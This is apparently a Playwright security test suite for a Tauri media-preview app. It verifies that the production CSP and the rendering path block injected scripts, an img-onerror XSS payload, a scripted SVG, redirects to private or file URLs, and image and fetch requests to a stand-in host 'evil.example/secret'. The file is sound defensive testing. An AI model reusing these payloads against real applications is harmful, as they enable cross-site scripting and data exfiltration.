import { expect, test } from "@playwright/test";
import mediaFixture from "../../src-tauri/tests/fixtures/media-preview.json" with { type: "json" };

test("the real Tauri production CSP permits the app but blocks active content and network escapes", async ({
  page,
}) => {
  await page.addInitScript(() => {
    const violations: string[] = [];
    Object.defineProperty(window, "__violations", { value: violations });
    document.addEventListener("securitypolicyviolation", (event) =>
      violations.push(event.violatedDirective),
    );
  });
  const response = await page.goto("/");
  const csp = response!.headers()["content-security-policy"];
  expect(csp).toContain("sha256-");
  expect(csp).not.toMatch(/unsafe-inline|unsafe-eval/);
  await expect(
    page.getByRole("heading", { name: "Add your next media" }),
  ).toBeVisible();
  const blockedRequests: string[] = [];
  await page.route("https://evil.example/**", (route) => {
    blockedRequests.push(route.request().url());
    return route.abort();
  });
  // DevTools evaluation bypasses CSP's eval check. Run the probe as a normal
  // same-origin script instead, without changing the production CSP header.
  await page.route("**/__csp_eval_probe.js", (route) =>
    route.fulfill({
      contentType: "text/javascript",
      body: `try { new Function("window.__attackRan=true")(); }
        catch { window.__evalBlocked=true; }`,
    }),
  );
  await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "window.__attackRan=true";
    document.body.append(script);
    const remote = document.createElement("script");
    remote.src = "https://evil.example/attack.js";
    document.body.append(remote);
    const iframe = document.createElement("iframe");
    iframe.src = "https://evil.example/frame";
    document.body.append(iframe);
    const base = document.createElement("base");
    base.href = "https://evil.example/";
    document.head.append(base);
    const image = document.createElement("img");
    image.src = "https://evil.example/secret";
    document.body.append(image);
    const button = document.createElement("button");
    button.setAttribute("onclick", "window.__attackRan=true");
    document.body.append(button);
    button.click();
    await new Promise<void>((resolve, reject) => {
      const probe = document.createElement("script");
      probe.src = "/__csp_eval_probe.js";
      probe.onload = () => resolve();
      probe.onerror = () =>
        reject(new Error("trusted eval probe did not load"));
      document.body.append(probe);
    });
    try {
      await fetch("https://evil.example/secret");
    } catch {
      /* expected CSP denial */
    }
  });
  await expect
    .poll(() => page.evaluate(() => Reflect.get(window, "__violations").length))
    .toBeGreaterThanOrEqual(6);
  expect(
    await page.evaluate(() => Reflect.get(window, "__attackRan")),
  ).toBeUndefined();
  expect(await page.evaluate(() => Reflect.get(window, "__evalBlocked"))).toBe(
    true,
  );
  expect(await page.evaluate(() => document.baseURI)).toBe(
    "http://127.0.0.1:4173/",
  );
  expect(blockedRequests).toEqual([]);
});

test("hostile metadata remains text and an approved remote SVG cannot execute in image context", async ({
  page,
}) => {
  const hostile =
    '<img src=x onerror="window.__attackRan=true"><a href="file:///C:/secret">open</a>';
  await page.addInitScript(
    ({ media, hostile }) => {
      const commands: string[] = [];
      Object.defineProperty(window, "__commands", { value: commands });
      Object.defineProperty(window, "__TAURI_INTERNALS__", {
        value: {
          invoke: async (command: string) => {
            commands.push(command);
            return {
              ...media,
              title: hostile,
              uploader: hostile,
              formats: media.formats.map((format) => ({
                ...format,
                formatNote: hostile,
              })),
            };
          },
        },
      });
    },
    { media: mediaFixture, hostile },
  );
  await page.route("https://i.ytimg.com/**", (route) =>
    route.fulfill({
      contentType: "image/svg+xml",
      body: '<svg xmlns="http://www.w3.org/2000/svg" width="160" height="90"><script>parent.__attackRan=true</script><rect width="160" height="90" fill="green"/></svg>',
    }),
  );
  await page.goto("/");
  await page
    .getByRole("textbox")
    .fill("https://www.youtube.com/watch?v=fixture");
  await page.getByRole("textbox").press("Enter");
  await expect(page.getByRole("heading", { name: hostile })).toBeVisible();
  const preview = page.getByRole("region", { name: "Media preview" });
  await expect(preview.locator("script,a,iframe,object")).toHaveCount(0);
  await expect
    .poll(() =>
      preview
        .getByRole("img")
        .evaluate((image: HTMLImageElement) => image.naturalWidth),
    )
    .toBe(160);
  expect(
    await page.evaluate(() => Reflect.get(window, "__attackRan")),
  ).toBeUndefined();
  expect(await page.evaluate(() => Reflect.get(window, "__commands"))).toEqual([
    "get_media_info",
  ]);
  expect(page.url()).toBe("http://127.0.0.1:4173/");
});

for (const destination of [
  "https://127.0.0.1:9/private",
  "http://i.ytimg.com/private",
  "file:///C:/private",
  "https://evil.example/private",
]) {
  test(`CSP blocks approved-thumbnail redirects to ${destination}`, async ({
    page,
  }) => {
    let escaped = false;
    await page.addInitScript(
      (media) =>
        Object.defineProperty(window, "__TAURI_INTERNALS__", {
          value: { invoke: async () => media },
        }),
      mediaFixture,
    );
    await page.route(destination, (route) => {
      escaped = true;
      return route.abort();
    });
    await page.route("https://i.ytimg.com/cover.jpg", (route) =>
      route.fulfill({ status: 302, headers: { location: destination } }),
    );
    await page.goto("/");
    await page
      .getByRole("textbox")
      .fill("https://www.youtube.com/watch?v=fixture");
    await page.getByRole("textbox").press("Enter");
    await expect(page.getByText("Thumbnail unavailable")).toBeVisible();
    expect(escaped).toBe(false);
    expect(page.url()).toBe("http://127.0.0.1:4173/");
    await expect(
      page.getByRole("heading", { name: mediaFixture.title! }),
    ).toBeVisible();
  });
}
